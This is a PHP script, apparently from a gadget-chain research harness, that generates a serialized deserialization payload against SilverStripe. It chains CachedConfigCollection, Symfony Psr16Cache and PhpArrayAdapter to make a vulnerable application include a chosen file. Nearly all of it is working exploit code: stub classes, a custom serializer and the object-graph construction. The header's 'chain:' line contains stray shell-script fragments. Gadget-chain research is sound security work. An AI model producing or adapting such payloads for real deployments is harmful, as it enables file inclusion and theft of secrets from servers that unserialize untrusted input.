<?php
/**
 * PHP deserialization-chain payload generator
 * project: silverstripe  chain: fr-include-cached
 * chain: set -u cd "$(dirname "$0")/../.." \|\| exit 1 export PATH=/data/phpggc-hunt/bin:$PATH id=fr-include-cached out="exh/work/$id"
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fr-include-cached.php > payload.ser
 */

namespace SilverStripe\Config\Collections {
#[\AllowDynamicProperties]
class CachedConfigCollection {
    public $cache;
    public $collection;
    public $collectionHash;
    public $collectionCreator;
    public $flush;
    public $building;
    public $nestFactory;
    public $middlewares;
}
}

namespace Symfony\Component\Cache {
#[\AllowDynamicProperties]
class Psr16Cache {
    public $createCacheItem;
    public $cacheItemPrototype;
    public $pool;
}
}

namespace Symfony\Component\Cache\Adapter {
#[\AllowDynamicProperties]
class PhpArrayAdapter {
    public $file;
    public $computing;
    public $pool;
}

#[\AllowDynamicProperties]
class NullAdapter {
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        $n += 3; // DateTime/DateTimeImmutable fragment always has 3 property values (date/timezone_type/timezone)
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if ($cn !== 'DateTimeZone' && method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('SilverStripe\\Config\\Collections\\CachedConfigCollection'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00cache", "\x00*\x00collection", "\x00SilverStripe\\Config\\Collections\\CachedConfigCollection\x00collectionHash", "\x00*\x00collectionCreator", "\x00*\x00flush", "\x00*\x00building", "\x00*\x00nestFactory", "\x00*\x00middlewares"];
$v2 = (new \ReflectionClass('Symfony\\Component\\Cache\\Psr16Cache'))->newInstanceWithoutConstructor();
$v2->__props = ["\x00Symfony\\Component\\Cache\\Psr16Cache\x00createCacheItem", "\x00Symfony\\Component\\Cache\\Psr16Cache\x00cacheItemPrototype", "\x00Symfony\\Component\\Cache\\Psr16Cache\x00pool"];
setp($v2, "createCacheItem", null);
setp($v2, "cacheItemPrototype", null);
$v5 = (new \ReflectionClass('Symfony\\Component\\Cache\\Adapter\\PhpArrayAdapter'))->newInstanceWithoutConstructor();
$v5->__props = ["\x00Symfony\\Component\\Cache\\Adapter\\PhpArrayAdapter\x00file", "\x00Symfony\\Component\\Cache\\Adapter\\PhpArrayAdapter\x00computing", "\x00Symfony\\Component\\Cache\\Adapter\\PhpArrayAdapter\x00pool"];
setp($v5, "file", "/data/phpggc-hunt/projects/silverstripe/exh/work/fr-include-cached/fr-secret.txt");
setp($v5, "computing", []);
$v8 = (new \ReflectionClass('Symfony\\Component\\Cache\\Adapter\\NullAdapter'))->newInstanceWithoutConstructor();
$v8->__props = [];
setp($v5, "pool", $v8);
setp($v2, "pool", $v5);
setp($v1, "cache", $v2);
$v9 = (new \ReflectionClass('Symfony\\Component\\Cache\\Adapter\\NullAdapter'))->newInstanceWithoutConstructor();
$v9->__props = [];
setp($v1, "collection", $v9);
setp($v1, "collectionHash", "deliberately-not-the-hash");
setp($v1, "collectionCreator", null);
setp($v1, "flush", false);
setp($v1, "building", false);
setp($v1, "nestFactory", null);
setp($v1, "middlewares", []);

echo hunt_ws($v1);
}
